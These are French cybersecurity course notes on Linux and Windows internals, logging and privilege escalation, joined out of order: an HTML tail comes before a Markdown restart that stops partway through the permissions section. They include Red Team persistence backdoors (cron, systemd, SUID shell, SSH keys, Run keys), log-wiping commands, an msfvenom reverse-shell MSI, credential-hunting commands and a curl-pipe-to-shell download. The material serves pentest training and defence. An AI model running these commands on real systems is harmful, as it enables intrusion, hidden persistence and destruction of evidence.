5. init system (systemd)              ← Premier processus user space (PID 1)
6. Services systemd                   ← SSH, network, etc.
7. Login (gdm, sddm, getty)           ← Écran de connexion
</code></pre>
<h3>Boot Windows</h3>
<pre><code>1. BIOS/UEFI
2. Windows Boot Manager (bootmgr)
3. Windows Loader (winload.exe)
4. Kernel (ntoskrnl.exe)
5. Session Manager (smss.exe)
6. csrss.exe + winlogon.exe
7. services.exe + lsass.exe
8. userinit.exe + explorer.exe
</code></pre>
<h3>Persistence techniques (Red Team)</h3>
<p><strong>Linux</strong> :</p>
<pre><code class="language-bash"># Crontab
echo "* * * * * /tmp/backdoor.sh" | crontab -

# systemd service
cat &gt; /etc/systemd/system/backdoor.service &lt;&lt; EOF
[Unit]
Description=Backdoor
[Service]
ExecStart=/tmp/backdoor.sh
[Install]
WantedBy=multi-user.target
EOF
systemctl enable backdoor.service

# .bashrc / .profile
echo "/tmp/backdoor.sh &amp;" &gt;&gt; ~/.bashrc

# SUID backdoor
cp /bin/bash /tmp/.b
chmod +s /tmp/.b
# /tmp/.b -p donne un shell root si exécuté par root

# SSH authorized_keys
echo "ssh-rsa AAAAB3N..." &gt;&gt; ~/.ssh/authorized_keys
</code></pre>
<p><strong>Windows</strong> :</p>
<pre><code class="language-cmd"># Registry Run keys
reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v "Updater" /t REG_SZ /d "C:\backdoor.exe"

# Scheduled Task
schtasks /create /sc onlogon /tn "Updater" /tr "C:\backdoor.exe"

# Service Windows
sc create "BackdoorSvc" binpath= "C:\backdoor.exe" start= auto
sc start "BackdoorSvc"

# WMI Event Subscription (très furtif)
# Plus complexe, voir techniques MITRE T1546.003
</code></pre>
<hr>
<h2>11. Journalisation et logs</h2>
<h3>Linux / Logs principaux</h3>
<pre><code class="language-bash">/var/log/auth.log         # Authentification (Debian)
/var/log/secure           # Authentification (RHEL)
/var/log/syslog           # Logs système généraux (Debian)
/var/log/messages         # Logs système généraux (RHEL)
/var/log/kern.log         # Logs kernel
/var/log/dmesg            # Logs boot
/var/log/wtmp             # Logins (binaire, voir avec `last`)
/var/log/btmp             # Logins échoués (binaire, voir avec `lastb`)
/var/log/apache2/*.log    # Logs Apache
/var/log/nginx/*.log      # Logs Nginx
~/.bash_history           # Historique commandes
</code></pre>
<p><strong>journalctl (systemd)</strong> :</p>
<pre><code class="language-bash"># Tous les logs
journalctl

# Service spécifique
journalctl -u ssh

# Logs depuis le dernier boot
journalctl -b

# Logs en live (-f comme tail)
journalctl -f
</code></pre>
<h3>Windows / Event Logs</h3>
<p>Logs centralisés dans <code>C:\Windows\System32\winevt\Logs\</code>.</p>
<p><strong>Logs principaux</strong> :</p>
<ul>
<li><strong>Security.evtx</strong> / Authentifications, audits</li>
<li><strong>System.evtx</strong> / Événements système, drivers</li>
<li><strong>Application.evtx</strong> / Applications</li>
<li><strong>Setup.evtx</strong> / Installation</li>
<li><strong>PowerShell</strong> (Microsoft-Windows-PowerShell/Operational.evtx)</li>
<li><strong>Sysmon</strong> (si installé)</li>
</ul>
<p><strong>Event IDs critiques à connaître</strong> :</p>
<pre><code>Security.evtx :
4624  → Logon réussi
4625  → Logon échoué
4634  → Logoff
4648  → Logon explicite avec credentials
4672  → Attribution de privilèges admin
4720  → Création de compte
4732  → Ajout à un groupe
4768  → TGT Kerberos demandé
4769  → TGS Kerberos demandé
4776  → Validation NTLM

System.evtx :
7045  → Installation de service
7036  → Service démarré/arrêté

Sysmon (extension Microsoft) :
1     → Création de processus
3     → Connexion réseau
7     → Image chargée (DLL)
10    → ProcessAccess (souvent attaque)
11    → File created
13    → Registry modification
</code></pre>
<p><strong>Lecture des Event Logs</strong> :</p>
<pre><code class="language-powershell"># Tous les événements Security
Get-EventLog -LogName Security -Newest 100

# Filtrer par Event ID
Get-WinEvent -FilterHashtable @{LogName='Security'; ID=4625}

# En CLI Linux (sur fichier .evtx exporté)
evtx_dump.py Security.evtx
</code></pre>
<h3>Effacement de traces (Red Team)</h3>
<p><strong>Linux</strong> :</p>
<pre><code class="language-bash"># Effacer le bash_history
&gt; ~/.bash_history
history -c
unset HISTFILE

# Empêcher le logging des commandes
export HISTFILE=/dev/null

# Effacer auth.log (root requis)
echo "" &gt; /var/log/auth.log

# Effacer entrées wtmp/utmp
utmpdump /var/log/wtmp &gt; /tmp/wtmp.txt
# Éditer le fichier
utmpdump -r /tmp/wtmp.txt &gt; /var/log/wtmp
</code></pre>
<p><strong>Windows</strong> :</p>
<pre><code class="language-cmd"># Effacer un Event Log (Administrator requis)
wevtutil cl Security
wevtutil cl System
wevtutil cl Application

# Effacer l'historique PowerShell
Remove-Item (Get-PSReadlineOption).HistorySavePath
</code></pre>
<p><strong>Note importante</strong> : Sur les systèmes correctement monitorés, l'effacement de logs est lui-même un événement loggé centralement (SIEM). Les Red Teamers expérimentés utilisent des techniques plus subtiles (manipulation de timestamps, log poisoning).</p>
<hr>
<h2>12. Privilege Escalation / Linux et Windows</h2>
<h3>Linux PrivEsc / Pistes principales</h3>
<p><strong>1. Sudo misconfiguration</strong> :</p>
<pre><code class="language-bash">sudo -l
# Si NOPASSWD sur des commandes utiles → exploit via GTFOBins
# Exemple : sudo NOPASSWD sur vim → :!/bin/sh
</code></pre>
<p><strong>2. SUID binaries</strong> :</p>
<pre><code class="language-bash">find / -perm -4000 -user root 2&gt;/dev/null
# Chaque binaire trouvé → vérifier sur GTFOBins
</code></pre>
<p><strong>3. Capabilities</strong> :</p>
<pre><code class="language-bash">getcap -r / 2&gt;/dev/null
# cap_setuid → exploit possible
</code></pre>
<p><strong>4. Cron jobs</strong> :</p>
<pre><code class="language-bash">cat /etc/crontab
ls -la /etc/cron.*
# Si un script root est writable par user → backdoor
</code></pre>
<p><strong>5. Kernel exploits</strong> :</p>
<pre><code class="language-bash">uname -a
# Version kernel ancienne → searchsploit
searchsploit linux kernel 4.4
</code></pre>
<p><strong>6. Mots de passe / clés exposés</strong> :</p>
<pre><code class="language-bash">grep -r "password" /etc 2&gt;/dev/null
grep -r "API_KEY" /home 2&gt;/dev/null
cat ~/.bash_history | grep -i "password"
find / -name "id_rsa" 2&gt;/dev/null
</code></pre>
<p><strong>7. Mauvaises permissions</strong> :</p>
<pre><code class="language-bash">find / -writable -type d 2&gt;/dev/null  # Dossiers writables
find / -name "*.conf" -writable 2&gt;/dev/null
</code></pre>
<p><strong>Outils d'énumération automatique</strong> :</p>
<ul>
<li><strong>LinPEAS</strong> : Le standard, exhaustif</li>
<li><strong>linenum.sh</strong> : Plus ancien mais efficace</li>
<li><strong>linux-exploit-suggester</strong> : Suggère des exploits kernel</li>
</ul>
<pre><code class="language-bash"># Téléchargement et exécution LinPEAS
curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh
</code></pre>
<h3>Windows PrivEsc / Pistes principales</h3>
<p><strong>1. Privilèges de mon compte</strong> :</p>
<pre><code class="language-powershell">whoami /priv
# SeImpersonatePrivilege → Potato attacks (PrintSpoofer, JuicyPotato)
# SeDebugPrivilege → debug LSASS
# SeBackupPrivilege → lecture SAM
# SeLoadDriverPrivilege → charger un driver vulnérable
</code></pre>
<p><strong>2. Services mal configurés</strong> :</p>
<pre><code class="language-powershell"># Services dont je peux modifier le binaire
accesschk.exe -uwcqv "Authenticated Users" *

# Services au path non-quoté (Unquoted Service Path)
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "C:\Windows"
</code></pre>
<p><strong>3. Tâches planifiées</strong> :</p>
<pre><code class="language-powershell">schtasks /query /fo LIST /v
# Chercher des tâches root avec scripts modifiables
</code></pre>
<p><strong>4. AlwaysInstallElevated</strong> :</p>
<pre><code class="language-cmd">reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated

# Si les deux = 1 → tout MSI s'exécute en SYSTEM
msfvenom -p windows/x64/shell_reverse_tcp LHOST=... LPORT=... -f msi -o exploit.msi
msiexec /quiet /qn /i exploit.msi
</code></pre>
<p><strong>5. Credentials en clair</strong> :</p>
<pre><code class="language-cmd"># Fichiers contenant peut-être des creds
findstr /si password *.txt *.xml *.config 2&gt;nul

# Mots de passe Windows stockés
cmdkey /list

# Wifi
netsh wlan show profile
netsh wlan show profile name="SSID" key=clear
</code></pre>
<p><strong>6. Kernel exploits</strong> :</p>
<pre><code class="language-cmd">systeminfo
# Note la version Windows et les KB installés
# → utiliser Windows-Exploit-Suggester ou Watson
</code></pre>
<p><strong>Outils d'énumération automatique</strong> :</p>
<ul>
<li><strong>WinPEAS</strong> : Équivalent Windows de LinPEAS</li>
<li><strong>PowerUp.ps1</strong> : Module PowerSploit</li>
<li><strong>SharpUp.exe</strong> : Version C# de PowerUp</li>
<li><strong>Seatbelt.exe</strong> : Énumération système exhaustive</li>
</ul>
<pre><code class="language-powershell"># Exécution WinPEAS
.\winPEASx64.exe
</code></pre>
<hr>
<h2>13. Mémo rapide</h2>
<pre><code>COMPARAISON LINUX / WINDOWS

Concept                  Linux                      Windows
─────────────────────────────────────────────────────────────────────
Superutilisateur         root (UID 0)              Administrator / SYSTEM
Shell par défaut         bash / sh                 cmd / powershell
Permissions              UGO + ACL (POSIX)         ACL (NTFS)
Hashes mots de passe     /etc/shadow                SAM (HKLM\SAM)
Logs principaux          /var/log/                  Event Viewer (.evtx)
Tâches planifiées        cron / systemd timers     Task Scheduler (schtasks)
Services                 systemd                    Services.msc / sc
Persistance shell        ~/.bashrc                  HKCU\Software\...\Run
Élévation                sudo                       UAC + runas
Package manager          apt / dnf / pacman         Add/Remove + winget

OUTILS PRIVESC

Linux  : LinPEAS, linux-exploit-suggester, GTFOBins
Windows: WinPEAS, PowerUp, Seatbelt, Watson, LOLBAS

COMMANDES RAPIDES UTILES

Linux                        Windows
─────────────────────────────────────────
whoami                       whoami
id                           whoami /all
ps aux                       tasklist
ls -la                       dir
cat /etc/passwd              net user
sudo -l                      whoami /priv
uname -a                     systeminfo
ip a                         ipconfig
netstat -tunlp               netstat -anob
find / -perm -4000           accesschk.exe
crontab -l                   schtasks /query

LIEUX SENSIBLES À VÉRIFIER

Linux :
~/.bash_history
~/.ssh/
~/.aws/credentials
/etc/sudoers
/etc/passwd, /etc/shadow
/var/log/auth.log
/tmp/, /var/tmp/

Windows :
C:\Users\&lt;user&gt;\AppData\
C:\Windows\System32\config\SAM
C:\Windows\System32\winevt\Logs\
HKCU\Software\Microsoft\Windows\CurrentVersion\Run
C:\inetpub\wwwroot\ (IIS)
C:\xampp\ (LAMP stack Windows)

RÉFLEXES PENTEST POST-EXPLOITATION

1. whoami / id           → qui suis-je ?
2. Privilèges / sudo -l  → que puis-je faire ?
3. Réseau                → où suis-je ?
4. Énumération auto      → LinPEAS / WinPEAS
5. Cibler une piste      → PrivEsc spécifique
6. Persistance           → cron / Run keys
7. Lateral movement      → autres machines accessibles
</code></pre>
<hr>
<h2>Références</h2>
<ul>
<li><strong>The Linux Programming Interface</strong> / Michael Kerrisk (le livre de référence Linux)</li>
<li><strong>Windows Internals</strong> / Mark Russinovich (le livre de référence Windows)</li>
<li><strong>GTFOBins</strong> : https://gtfobins.github.io/ (Linux SUID/sudo abuse)</li>
<li><strong>LOLBAS</strong> : https://lolbas-project.github.io/ (Windows binaires natifs détournés)</li>
<li><strong>HackTricks</strong> : https://book.hacktricks.xyz/</li>
<li><strong>PEASS-ng</strong> : https://github.com/peass-ng/PEASS-ng (LinPEAS + WinPEAS)</li>
<li><strong>Living Off The Land Binaries</strong> : https://lolbas-project.github.io/</li>
<li><strong>MITRE ATT&amp;CK</strong> : https://attack.mitre.org/</li>
<li><strong>OWASP Logging Cheat Sheet</strong> : https://cheatsheetseries.owasp.org/cheatsheets/Logging_Cheat_Sheet.html</li>
<li><strong>Linux Privilege Escalation</strong> : https://book.hacktricks.xyz/linux-hardening/privilege-escalation</li>
<li><strong>Windows Privilege Escalation</strong> : https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation</li>
</ul>
<hr>
<p><em>Notes de formation / Jedha Cybersécurité / Fullstack RNCP Niveau 6.</em></p></body></html># Systèmes d'Exploitation / Fondamentaux et Sécurité

> Mes notes sur les systèmes d'exploitation : comment ils fonctionnent en interne et l'impact sécurité de chaque mécanisme.
> Couvre Linux et Windows. Objectif : comprendre l'OS au niveau qui me permet d'attaquer ou de défendre intelligemment.

---

## Table des matières

1. [[À quoi sert un OS](https://claude.ai/chat/5a209514-14f8-4329-b21f-84de37bc6371#1-%C3%A0-quoi-sert-un-os)](#1-à-quoi-sert-un-os)
2. [[Architecture générale d'un OS](https://claude.ai/chat/5a209514-14f8-4329-b21f-84de37bc6371#2-architecture-g%C3%A9n%C3%A9rale-dun-os)](#2-architecture-générale-dun-os)
3. [[Le kernel / Le cœur de l'OS](https://claude.ai/chat/5a209514-14f8-4329-b21f-84de37bc6371#3-le-kernel--le-c%C5%93ur-de-los)](#3-le-kernel--le-cœur-de-los)
4. [[Les processus et threads](https://claude.ai/chat/5a209514-14f8-4329-b21f-84de37bc6371#4-les-processus-et-threads)](#4-les-processus-et-threads)
5. [[La gestion mémoire](https://claude.ai/chat/5a209514-14f8-4329-b21f-84de37bc6371#5-la-gestion-m%C3%A9moire)](#5-la-gestion-mémoire)
6. [[Le système de fichiers](https://claude.ai/chat/5a209514-14f8-4329-b21f-84de37bc6371#6-le-syst%C3%A8me-de-fichiers)](#6-le-système-de-fichiers)
7. [[Utilisateurs, permissions, privilèges](https://claude.ai/chat/5a209514-14f8-4329-b21f-84de37bc6371#7-utilisateurs-permissions-privil%C3%A8ges)](#7-utilisateurs-permissions-privilèges)
8. [[Linux / Fondamentaux et sécurité](https://claude.ai/chat/5a209514-14f8-4329-b21f-84de37bc6371#8-linux--fondamentaux-et-s%C3%A9curit%C3%A9)](#8-linux--fondamentaux-et-sécurité)
9. [[Windows / Fondamentaux et sécurité](https://claude.ai/chat/5a209514-14f8-4329-b21f-84de37bc6371#9-windows--fondamentaux-et-s%C3%A9curit%C3%A9)](#9-windows--fondamentaux-et-sécurité)
10. [[Boot process et persistance](https://claude.ai/chat/5a209514-14f8-4329-b21f-84de37bc6371#10-boot-process-et-persistance)](#10-boot-process-et-persistance)
11. [[Journalisation et logs](https://claude.ai/chat/5a209514-14f8-4329-b21f-84de37bc6371#11-journalisation-et-logs)](#11-journalisation-et-logs)
12. [[Privilege Escalation / Linux et Windows](https://claude.ai/chat/5a209514-14f8-4329-b21f-84de37bc6371#12-privilege-escalation--linux-et-windows)](#12-privilege-escalation--linux-et-windows)
13. [[Mémo rapide](https://claude.ai/chat/5a209514-14f8-4329-b21f-84de37bc6371#13-m%C3%A9mo-rapide)](#13-mémo-rapide)

---

## 1. À quoi sert un OS

Un système d'exploitation (OS) est l'intermédiaire entre le matériel et les applications. Sans lui, chaque programme devrait gérer lui-même la mémoire, les fichiers, le réseau, les périphériques. L'OS centralise tout ça et expose des APIs aux applications.

**Fonctions principales** :
- Gestion des processus (qui s'exécute, quand, avec quelles ressources)
- Gestion de la mémoire (allocation, isolation entre processus)
- Gestion du système de fichiers (lecture/écriture, organisation)
- Gestion des utilisateurs et permissions
- Communication avec le matériel (drivers)
- Sécurité (isolation, contrôle d'accès, journalisation)

**Pourquoi un pentester doit comprendre l'OS** :

Toute exploitation post-intrusion (privilege escalation, lateral movement, persistence) dépend de la maîtrise de l'OS. Sans cette base, on reste bloqué au niveau "user shell" sans pouvoir progresser.

**Les deux familles principales** :
- **Unix-like** (Linux, macOS, BSD, Solaris) / Open ou semi-open, philosophie modulaire
- **Windows** (NT-based) / Closed source, écosystème AD, dominant en entreprise

---

## 2. Architecture générale d'un OS

### Les couches d'abstraction

```
┌─────────────────────────────────────────┐
│   Applications utilisateur               │  ← Mes programmes (Firefox, Burp, etc.)
├─────────────────────────────────────────┤
│   Bibliothèques système (libc, .dll)     │  ← APIs standards
├─────────────────────────────────────────┤
│   Appels système (syscalls)              │  ← Interface entre user et kernel
├─────────────────────────────────────────┤
│   Kernel (noyau)                         │  ← Cœur de l'OS, mode privilégié
├─────────────────────────────────────────┤
│   Hardware (CPU, RAM, disque, réseau)    │  ← Matériel physique
└─────────────────────────────────────────┘
```

### User space vs Kernel space

C'est la séparation fondamentale qui rend les OS modernes sécurisés.

**Kernel space (anneau 0)** :
- Accès direct au matériel
- Mode privilégié du CPU
- Peut tout faire
- Un crash ici = écran bleu / kernel panic

**User space (anneau 3)** :
- Accès indirect au matériel via syscalls
- Mode restreint du CPU
- Ne peut pas écrire directement en mémoire d'un autre processus
- Un crash ici = juste l'application qui plante

**Impact sécurité** :

```
Une vulnérabilité user space → l'attaquant a un shell utilisateur
Une vulnérabilité kernel space → l'attaquant a un contrôle total (LPE, Local Privilege Escalation)
```

Les exploits kernel sont les plus précieux car ils donnent un accès root/SYSTEM immédiat.

### Les syscalls / Les appels système

Pont entre user space et kernel space. Quand une application veut faire quelque chose qui nécessite des privilèges (ouvrir un fichier, créer un processus, accéder au réseau), elle fait un syscall.

**Exemples Linux** :
```c
open()      // Ouvrir un fichier
read()      // Lire dans un fichier
write()     // Écrire dans un fichier
fork()      // Créer un nouveau processus
execve()    // Remplacer le processus actuel par un autre
socket()    // Créer un socket réseau
mmap()      // Mapper de la mémoire
```

**Pourquoi c'est important en sécurité** :
- **EDR/AV** / Les outils de détection hookent les syscalls pour observer le comportement
- **Évasion** / Les malwares avancés utilisent des syscalls directs pour éviter les hooks
- **Sandbox escape** / Exploiter une mauvaise gestion des syscalls pour s'échapper

**En pratique** :
```bash
# Linux : strace montre tous les syscalls d'un processus
strace ls
# → open("/etc/ld.so.cache", O_RDONLY|O_CLOEXEC) = 3
# → read(3, "...", 832) = 832
# → openat(AT_FDCWD, ".", O_RDONLY|...) = 3
```

---

## 3. Le kernel / Le cœur de l'OS

### Types de kernels

**Kernel monolithique** (Linux, BSD) / Tout est intégré au kernel : drivers, système de fichiers, réseau. Performant mais grand.

**Microkernel** (QNX, Minix) / Minimal, juste ce qui est nécessaire. Drivers et services tournent en user space. Plus sûr mais plus lent.

**Hybrid kernel** (Windows NT, macOS XNU) / Compromis entre les deux.

### Linux Kernel Modules (LKM)

Le kernel Linux est modulaire. On peut charger/décharger des fonctionnalités à la volée :

```bash
# Lister les modules chargés
lsmod

# Charger un module
sudo modprobe nf_conntrack

# Informations sur un module
modinfo nf_conntrack

# Décharger un module
sudo rmmod nf_conntrack
```

**Impact sécurité** :

Les **rootkits kernel** s'installent souvent comme modules. Une fois chargés, ils peuvent :
- Cacher des processus
- Cacher des fichiers
- Hooker des syscalls pour intercepter/modifier les données
- Persister à travers les reboots

**Détection** :
```bash
# Comparer les processus visibles avec ce que le kernel rapporte
ps aux | wc -l
ls /proc | grep -E "^[0-9]+" | wc -l
# Si différent → suspect

# Vérifier les modules chargés non standards
lsmod | grep -v -E "^(Module|...)"
```

### Windows Kernel

Windows utilise un kernel hybride (NT kernel). Les composants clés :

- **NTOSKRNL.EXE** / Le kernel lui-même
- **HAL.DLL** / Hardware Abstraction Layer
- **WIN32K.SYS** / Sous-système graphique (souvent vulnérable)
- **NTDLL.DLL** / Interface user-mode vers le kernel

**Drivers signés** : Depuis Windows Vista, les drivers kernel doivent être signés numériquement. Cela complique l'installation de rootkits, mais les attaquants utilisent :
- Des drivers légitimes vulnérables (BYOVD / Bring Your Own Vulnerable Driver)
- Des certificats compromis ou volés

---

## 4. Les processus et threads

### Différence processus vs thread

**Processus** / Un programme en cours d'exécution. Possède sa propre mémoire isolée, ses fichiers ouverts, ses permissions.

**Thread** / Unité d'exécution à l'intérieur d'un processus. Plusieurs threads dans un même processus partagent la mémoire.

```
Processus Firefox
├── Thread principal (interface)
├── Thread réseau (téléchargements)
├── Thread JavaScript (par onglet)
└── Thread audio
```

### Cycle de vie d'un processus

```
1. fork() ou CreateProcess() → naissance
2. exec() → chargement du code
3. running → exécution
4. waiting → en attente (I/O, signal)
5. terminated → fin (exit, kill, segfault)
```

### Voir les processus

**Linux** :
```bash
# Tous les processus en cours
ps aux
ps -ef

# Arbre des processus
pstree -p

# Processus en temps réel
top
htop  # version améliorée

# Informations détaillées d'un processus
cat /proc/<PID>/status
cat /proc/<PID>/cmdline
ls -la /proc/<PID>/  # fichiers ouverts, mémoire, etc.
```

**Windows** :
```powershell
# Liste des processus
tasklist
Get-Process

# Détails d'un processus
Get-Process notepad | Format-List *

# Tuer un processus
taskkill /PID 1234 /F
Stop-Process -Id 1234 -Force
```

### Impact sécurité des processus

**Process injection** / Injecter du code dans un processus légitime. Technique très utilisée par les malwares pour échapper aux EDR.

```
Techniques classiques :
- DLL injection (Windows)
- Process Hollowing (créer un processus suspendu et remplacer son code)
- APC Injection (Asynchronous Procedure Call)
- Reflective DLL Injection (sans toucher au disque)
```

**Pourquoi c'est efficace** : Le processus injecté est légitime (Chrome, explorer.exe), donc l'AV/EDR ne le bloque pas.

**Détection** :
- Comparer les modules chargés (`Get-Process | Get-ProcessModule`)
- Sysmon Event ID 8 (CreateRemoteThread)
- Sysmon Event ID 10 (ProcessAccess)

---

## 5. La gestion mémoire

### Mémoire virtuelle

Chaque processus voit un espace mémoire **virtuel** géré par l'OS. Cet espace est mappé sur la mémoire physique de manière transparente.

```
Mémoire virtuelle du processus       Mémoire physique réelle
┌─────────────────────┐
│  0x0000000000000000 │
│  ...                │
│  Code (.text)       │ → page 4242 RAM
│  Données (.data)    │ → page 7831 RAM
│  Heap               │ → page 1024 RAM
│  ...                │
│  Stack              │ → page 9999 RAM
│  ...                │
│  0xFFFFFFFFFFFFFFFF │
└─────────────────────┘
```

**Avantages** :
- Isolation entre processus (firefox ne peut pas lire la mémoire de chrome)
- Plus de mémoire utilisable qu'il n'y en a physiquement (swap)
- Sécurité (pages non exécutables, ASLR)

### Layout d'un processus en mémoire

```
0xFFFFFFFF ┌──────────────────┐
           │  Kernel space    │  ← Inaccessible en user mode
           ├──────────────────┤
           │  Stack           │  ← Variables locales, retours de fonction
           │  ↓ (grows down)  │
           │                  │
           │  ↑ (grows up)    │
           │  Heap            │  ← malloc(), new, allocations dynamiques
           ├──────────────────┤
           │  BSS             │  ← Variables non initialisées
           │  Data            │  ← Variables initialisées
           │  Text (code)     │  ← Instructions du programme
0x00000000 └──────────────────┘
```

### Vulnérabilités mémoire classiques

**Buffer Overflow** :
```c
void vulnerable() {
    char buffer[64];
    gets(buffer);  // Pas de limite de taille → overflow possible
}
```
Si l'attaquant envoie 100 caractères, les 36 caractères en trop écrasent la mémoire adjacente, potentiellement l'adresse de retour de la fonction → exécution de code arbitraire.

**Use-After-Free** :
```c
char *p = malloc(100);
free(p);
strcpy(p, "data");  // Utilisation après libération → comportement indéfini
```

**Heap Overflow** / Format String / Integer Overflow** / etc.

### Protections modernes

**ASLR (Address Space Layout Randomization)** / Les adresses des sections mémoire (stack, heap, libraries) sont randomisées à chaque exécution. Empêche les exploits qui dépendent d'adresses connues.

```bash
# Vérifier l'ASLR sur Linux
cat /proc/sys/kernel/randomize_va_space
# 0 = désactivé, 1 = partiel, 2 = complet (par défaut)
```

**DEP/NX (Data Execution Prevention)** / Marquage des pages mémoire comme "non exécutables". Empêche l'exécution de code depuis la stack ou le heap.

**Stack Canaries** / Valeur aléatoire placée entre les variables locales et l'adresse de retour. Vérifiée avant le retour de fonction. Si modifiée → crash contrôlé.

**RELRO / Fortify Source / PIE** / Autres protections du compilateur GCC.

### Vérifier les protections d'un binaire

```bash
# Outil checksec
checksec --file=/bin/ls

# Sortie typique
RELRO     STACK CANARY  NX     PIE     FORTIFY
Full      Yes           Yes    Yes     Yes
```

---

## 6. Le système de fichiers

### Structure générale

Un système de fichiers organise les données sur le disque. Les principaux :

| OS | Système de fichiers | Caractéristiques |
|---|---|---|
| Linux | ext4 | Standard, fiable, journal |
| Linux | btrfs, ZFS | Snapshots, copy-on-write |
| Linux | XFS | Performance grands volumes |
| Windows | NTFS | Permissions, journal, encryption |
| Windows | ReFS | Plus moderne, intégrité |
| Mac | APFS | Snapshots, encryption |

### Hiérarchie Linux (FHS / Filesystem Hierarchy Standard)

```
/
├── bin/        # Binaires essentiels (ls, cat, mv)
├── boot/       # Kernel + bootloader
├── dev/        # Périphériques (disques, terminaux)
├── etc/        # Fichiers de configuration système
├── home/       # Répertoires utilisateurs (/home/pierre)
├── lib/        # Bibliothèques partagées (.so)
├── media/      # Points de montage temporaires (USB, CD)
├── mnt/        # Points de montage permanents
├── opt/        # Logiciels optionnels
├── proc/       # Système de fichiers virtuel (état du kernel)
├── root/       # Home de l'utilisateur root
├── sbin/       # Binaires système (mount, fdisk)
├── srv/        # Données pour services
├── sys/        # Système de fichiers virtuel (matériel)
├── tmp/        # Fichiers temporaires (vidé au reboot)
├── usr/        # Programmes installés par l'utilisateur
└── var/        # Données variables (logs, caches, mails)
```

### Hiérarchie Windows

```
C:\
├── Program Files\      # Logiciels 64-bit
├── Program Files (x86)\ # Logiciels 32-bit
├── ProgramData\        # Données partagées entre utilisateurs
├── Users\              # Profils utilisateurs
│   ├── Public\
│   └── Pierre\
│       ├── AppData\    # Données d'applications
│       │   ├── Local\
│       │   ├── LocalLow\
│       │   └── Roaming\
│       ├── Desktop\
│       └── Documents\
├── Windows\
│   ├── System32\       # Binaires système 64-bit (oui c'est confus)
│   ├── SysWOW64\       # Binaires système 32-bit
│   ├── Temp\
│   └── ...
└── Boot\               # Bootloader
```

### Fichiers à connaître en pentest

**Linux** :
```bash
# Comptes utilisateurs
/etc/passwd              # Liste des users (lisible par tous)
/etc/shadow              # Hashes des mots de passe (root only)
/etc/group               # Groupes
/etc/sudoers             # Permissions sudo

# Configuration
/etc/hosts               # Mapping IP → hostname
/etc/resolv.conf         # Serveurs DNS
/etc/ssh/sshd_config     # Configuration SSH server
/etc/crontab             # Tâches planifiées

# Logs
/var/log/auth.log        # Authentifications (Debian/Ubuntu)
/var/log/secure          # Authentifications (RedHat/CentOS)
/var/log/syslog          # Logs système généraux
/var/log/apache2/*.log   # Logs Apache
/var/log/nginx/*.log     # Logs Nginx

# Données sensibles à chercher en pentest
~/.bash_history          # Historique des commandes
~/.ssh/id_rsa            # Clés SSH privées
~/.ssh/known_hosts       # Hosts connus
~/.ssh/authorized_keys   # Clés autorisées
~/.aws/credentials       # Credentials AWS
~/.docker/config.json    # Credentials Docker
```

**Windows** :
```cmd
# Configuration
C:\Windows\System32\config\SAM       # Base SAM (hashes locaux)
C:\Windows\System32\config\SYSTEM    # Clé de chiffrement SAM
C:\Windows\System32\drivers\etc\hosts # Hosts
C:\Windows\WindowsUpdate.log         # Logs Windows Update

# Logs
C:\Windows\System32\winevt\Logs\      # Event Logs (.evtx)
  - Security.evtx
  - System.evtx
  - Application.evtx

# Données sensibles
C:\Users\<user>\NTUSER.DAT            # Registry du user
C:\Users\<user>\AppData\Roaming\      # Données apps
C:\Users\<user>\Documents\            # Documents utilisateur
```

### Permissions et ACL

**Linux / Modèle UGO (User, Group, Other)** :

```bash
ls -la /etc/passwd
-rw-r--r-- 1 root root 2547 May 27 10:00 /etc/passwd

# Décomposition :
# - : type (- file, d directory, l link)
# rw- : permissions owner (read, write, no execute)
# r-- : permissions group (read only)
# r-- : permissions other (read only)
```

**Permissions spéciales** :
- **SUID** (`chmod 4755`) / Le binaire s'exécute avec les droits du propriétaire
- **SGID** (`chmod 2755`) / Idem avec le groupe
- **Sticky bit** (`chmod 1777`) / Seul le propriétaire peut supprimer

**Impact sécurité majeur** : Les binaires SUID root sont une source classique de privilege escalation.

```bash
# Lister tous les SUID root
find / -perm -4000 -user root 2>/dev/null

# Exemples de SUID légitimes
/usr/bin/sudo
/usr/bin/passwd
/bin/ping
/bin/su

# Si un binaire non standard est SUID, c'est suspect
```

**Site de référence** : [[GTFOBins](https://gtfobins.github.io/)](https://gtfobins.github.io/) liste les binaires UNIX qui peuvent être abusés pour escalader (vim SUID, awk SUID, etc.).

**Windows / ACL (Access Control Lists)** :

Windows utilise un système beaucoup plus granulaire :

```powershell
# Voir les ACL d'un fichier
Get-Acl C:\sensitive.txt | Format-List

# Voir les permissions effectives
icacls C:\sensitive.txt

# Sortie type :
# BUILTIN\Administrators:(F)       # Full control
# NT AUTHORITY\SYSTEM:(F)
# Users:(R,X)                       # Read + Execute
```

---

## 7. Utilisateurs, permissions, privilèges

### Comptes Linux

```bash
# Lister les utilisateurs
cat /etc/passwd

# Format : username:x:UID:GID:GECOS:home:shell
# root:x:0:0:root:/root:/bin/bash
# pierre:x:1000:1000:Pierre,,,:/home/pierre:/bin/bash
# www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
```

**Utilisateurs spéciaux** :
- **root** (UID 0) / Pouvoirs absolus
- **System users** (UID 1-999) / Comptes pour services (www-data, mysql, postgres)
- **Regular users** (UID 1000+) / Comptes humains

**Sudoers** :
```bash
# Configuration sudo
cat /etc/sudoers
# pierre  ALL=(ALL) NOPASSWD: /usr/bin/apt update

# Ma config sudo
sudo -l
```

### Comptes Windows

**Types de comptes** :
- **SYSTEM** / Compte le plus privilégié (équivalent à root)
- **Administrator** / Admin local
- **Standard User** / Utilisateur sans privilèges
- **Guest** / Compte invité (désactivé par défaut)
- **Service accounts** / NetworkService, LocalService

**Voir les comptes** :
```cmd
# CLI
net user
net localgroup administrators

# PowerShell
Get-LocalUser
Get-LocalGroupMember -Group "Administrators"
```

### Tokens et privilèges Windows

Windows utilise un système de **tokens d'accès** qui contiennent les SID (Security Identifiers) et privilèges du processus.

```powershell
# Voir mes privilèges actuels
whoami /priv
whoami /groups

# Privilèges critiques à chercher :
# SeImpersonatePrivilege   → exploits Potato (PrintSpoofer, JuicyPotato)
# SeDebugPrivilege         → debug de tout processus
